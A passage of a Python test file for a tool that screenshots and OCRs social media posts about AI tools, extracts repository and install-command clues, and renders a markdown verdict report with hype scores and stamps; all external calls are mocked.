    assert r["shots"]["taken"] == 3 and r["shots"]["ocr_engine"] == "fake-ocr"
    assert {c["kind"] for c in r["clues"]} >= {"github_repo", "npm_install"}   # same clue path as frames
    assert r["status"] == "OK"


def test_pipeline_screenshots_flag_skips_ytdlp(T, tmp_path, monkeypatch):
    _dedupe_by_content(monkeypatch, T)
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": False, "tried": [], "blocked": None})

    def boom(*a, **k):
        raise AssertionError("yt-dlp must not run when --screenshots forces the browser")

    monkeypatch.setattr(T, "clip", boom)
    called = []
    monkeypatch.setattr(T, "capture_shots", lambda url, d, i=2.0, m=60.0, b="auto", s=False: called.append((i, m)) or _shots_result(tmp_path, 2))
    monkeypatch.setattr(T, "ocr_file", lambda f: "")
    monkeypatch.setattr(T, "match", lambda clues, offline=False, limit_terms=4: {"terms": [], "candidates": [], "web_provider": None, "skipped": []})
    T.pipeline(["https://social.example/p/1"], out_dir=tmp_path / "o", screenshots=True, shot_interval=3.0, shot_max_seconds=20.0)
    assert called == [(3.0, 20.0)]


def test_pipeline_no_screenshots_when_download_worked(T, tmp_path, monkeypatch):
    vid = tmp_path / "clip.mp4"
    vid.write_bytes(b"x")
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": True, "backend": "http", "text": "a post about a tool", "meta": {}, "tried": []})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "DOWNLOADED", "video": vid.as_posix()})
    monkeypatch.setattr(T, "extract_frames", lambda v, d: {"kept": [], "near_duplicates_dropped": 0, "dir": d.as_posix()})
    monkeypatch.setattr(T, "ocr_frames", lambda d, names: {"engine": None, "frames": [], "text": "", "note": None})
    monkeypatch.setattr(T, "capture_shots", lambda *a, **k: (_ for _ in ()).throw(AssertionError("no screenshots needed")))
    monkeypatch.setattr(T, "match", lambda clues, offline=False, limit_terms=4: {"terms": [], "candidates": [], "web_provider": None, "skipped": []})
    r = T.pipeline(["https://social.example/p/1"], out_dir=tmp_path / "o")
    assert "shots" not in r


def test_pipeline_blocked_screenshots_hint(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": False, "tried": [], "blocked": None})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "BLOCKED_BY_SITE"})
    monkeypatch.setattr(T, "capture_shots", lambda *a, **k: {"status": "BLOCKED_BY_SITE", "files": [], "tried": [], "hint": T.STEALTH_HINT, "stealth": False})
    r = T.pipeline(["https://social.example/p/1"], out_dir=tmp_path / "o")
    assert r["status"] == "BLOCKED_BY_SITE" and "--stealth" in r["ask_user"]


def test_shots_cli_defaults(T, tmp_path, monkeypatch, capsys):
    import argparse
    ap = argparse.ArgumentParser()
    T.register(ap.add_subparsers(dest="cmd"))
    a = ap.parse_args(["shots", "https://social.example/p/1"])
    assert a.interval == 2.0 and a.max_seconds == 60.0 and a.stealth is False and a.browser == "auto"
    assert ap.parse_args(["check", "--screenshots", "https://x.example/p"]).screenshots is True
    assert ap.parse_args(["check", "https://x.example/p"]).screenshots is False
    _dedupe_by_content(monkeypatch, T)
    monkeypatch.setattr(T, "capture_shots", lambda *a, **k: _shots_result(tmp_path, 2))
    monkeypatch.setattr(T, "ocr_engine_name", lambda: "fake-ocr")
    monkeypatch.setattr(T, "ocr_file", lambda f: "pip install magicprompt")
    a.out = str(tmp_path / "out")
    a.no_ocr = False
    T.cmd_shots(a)
    j = json.loads(capsys.readouterr().out)
    assert j["status"] == "OK" and j["taken"] == 2 and any(c["kind"] == "pip_install" for c in j["clues"])
    assert T.rewrite_argv(["shots", "https://x.example/p"]) == ["shots", "https://x.example/p"]


def test_report_flags_stamps(T):
    r = {"bullshit_level": 500, "verdict": "OVERSOLD",
         "parts": [{"part": "bait phrasing in the post", "points": 100, "evidence": ["comment AI"]},
                   {"part": "no repository or model found behind the post", "points": 300, "evidence": []}],
         "match": {"candidates": []}}
    md = T.render_markdown(r)
    assert "Flags: LINK-BAIT  NO REPO" in md
    r2 = {"bullshit_level": 100, "verdict": "LIKELY REAL", "parts": [],
          "match": {"candidates": [{"source": "github", "id": "example/tool", "confidence": 0.9, "state": "exists", "evidence": []}]},
          "audit": {"repo": "example/tool", "verdict": "CLEAN", "risk_score": 0}}
    md2 = T.render_markdown(r2)
    assert "REAL REPO FOUND: example/tool" in md2 and "AUDIT: CLEAN" in md2


def test_closing_stamp_only_for_link_bait(T):
    bait = {"bullshit_level": 500, "verdict": "OVERSOLD",
            "parts": [{"part": "bait phrasing in the post", "points": 100, "evidence": ["comment AI"]}]}
    md = T.render_markdown(bait)
    assert md.rstrip().endswith("F*** YOU. HERE'S THE ACTUAL REPO.")
    plain = {"bullshit_level": 100, "verdict": "LIKELY REAL", "parts": []}
    assert "HERE'S THE ACTUAL REPO" not in T.render_markdown(plain)
    no_repo = {"bullshit_level": 400, "verdict": "OVERSOLD",
               "parts": [{"part": "bait phrasing in the post", "points": 100, "evidence": ["comment AI"]},
                         {"part": "no repository or model found behind the post", "points": 300, "evidence": []}]}
    assert T.closing_stamp(no_repo) == ""
    unver = {"bullshit_level": 100, "verdict": "UNVERIFIABLE",
             "parts": [{"part": "bait phrasing in the post", "points": 100, "evidence": ["comment AI"]}]}
    assert T.closing_stamp(unver) == ""
